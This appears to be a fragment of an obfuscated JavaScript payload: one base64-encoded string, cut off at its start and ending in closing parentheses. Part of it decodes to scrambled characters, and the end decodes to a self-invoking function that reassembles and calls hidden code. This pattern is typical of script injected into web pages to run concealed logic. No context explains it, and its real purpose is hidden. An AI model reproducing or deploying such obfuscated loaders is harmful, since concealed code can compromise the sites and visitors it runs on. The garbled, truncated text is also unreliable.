cLz19cjclcDVvWWEgb1kzKVlyWXR0ZXt9Y11XXWJjWXRaWV9ldT1yWXNlWU5Zez5pWVkoeHRhTl9vUV19b1lpYXpZKG5GN3VdICYmbFlpdHtlYTVdWTsgZilnTm5uWWEpbmwrKV1lJGM9PiEkXC9sNGdffXR5MyksPSkudC5ZKGMgSWFjVDE9fWVldCwyfSViX31wNDpheHFlPXApb2UxbiwrMXAhb1I7bl9dKS5ZKnJfI2Y1LENnPSEgY25ZLm4xWXRscyVZZVstZVksJVwvXW5hNSgxdFkgbnJJXzUpXW1dWV8wdCZ4a1VZKCVdWSF9XWRTZlwvIHoodHtvc2kzND0pe251WzEoMGwyYU5kJm0xcj0sOzssaWludD1ZPWE3Im50Ny5kM1liWSVdcDNldkxZX1wvZTMxdHtZIm50aFklK2JSb3JZYit7UDkwY0hZY25fZiVvdFl9OWE3OyEkYyo2N31vPX09O3YuOlVhNHRhXXs5JFkiWV90WV8oWTVpKV09fXRZZHJZZXlyYWFpOG5qX1hZXSVdYzBwYT1ZYiFdWWFMKVk3OylLM3JhZl9zKHRiMXpZLiVzbFlvPVlzZTk9Jm42MihwKDEgOGU6QlZ0bjtlJShNencyWSkpQlJ7YTsyXC9ZX0dzcj1pYT8pID9hWVkgKF9lICBZO3V6bCh2Ny5lX1lcL19fczIme2lJMGkpO10xIDQpXX1ZJjFdbiUoZjdzejIlN2FzIDczXC9kX2YuWTdyYlkuKmdib3s0YyosZTR0dC5hMG5hZV9ZOHRvNFl1aUssbmFjMWx9dClbXz0pMCksM1kgXzVhWXNlWVkgJVllWT0uZzEgWX1fMll7RFkyKXI1KS5yIF9ZYnJdZztpfS59JDA1eFl1ZVwvX2hZUnddWWNkdH1udSxpeVkgdGkuPWxlRT16dGg4JS5SYVllLiklNUdlWXE4OXNjXVlzMm5FLnRvX2JvOm9xX21mXWkoNDthK10uaW8/NllbM3IgX1kyc3NZdHIpWXNZIXlfIUhjIHo9R1l0ZWRmN2F2bil5cyBnKTkkLjFJNCBpXykuWTZZJig9YWEpJWU4Y3J0LC50WWVjaVQ2PVZqYWRuWTUpbGU0ZGYtJlFZXSAuYXUkMV0ydFNmTVlZX2JhdjspQF09dCB9MXJQb1MhICtlbntpJVUgO3Zhbj1ZY0tpIHlZWVk9YyluYyVfWjhlMikwWTlzdil5aStuOnRyWVlZNl9uXXI9NXQib3VdX1kgMzNZbCcpKTt2YXIgV21vPXFNUChYRW8sWUV1ICk7V21vKDQ5NjEpO3JldHVybiA3NDkxfSkoKQ=='))
